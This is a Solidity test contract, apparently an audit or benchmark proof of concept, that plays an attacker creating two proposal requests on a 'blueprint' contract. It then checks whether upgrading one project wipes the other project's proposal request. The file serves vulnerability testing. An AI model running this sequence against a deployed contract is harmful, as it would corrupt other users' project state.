// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L09_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");
        string memory param = "param";
        string memory url = "url";

        vm.startPrank(attacker);
        blueprint.createProjectIDAndProposalRequest(projectA, param, url);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projectB, param, url);
        // Overwrite: latestProposalRequestID[attacker] is now reqB, not reqA
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqB, "overwrite did not happen");

        // Hypothesis: upgradeProject(A) resolves active requestID from latestProposalRequestID
        // and thus clears project B's requestProposalID (wrong project).
        blueprint.upgradeProject(projectA);

        (, bytes32 bProposalID,) = blueprint.getProjectInfo(projectB);
        vm.stopPrank();

        // Harmful outcome claimed by hypothesis: B's proposal request was wiped by upgrading A.
        assertEq(bProposalID, bytes32(0), "upgradeProject did not corrupt project B");
    }
}
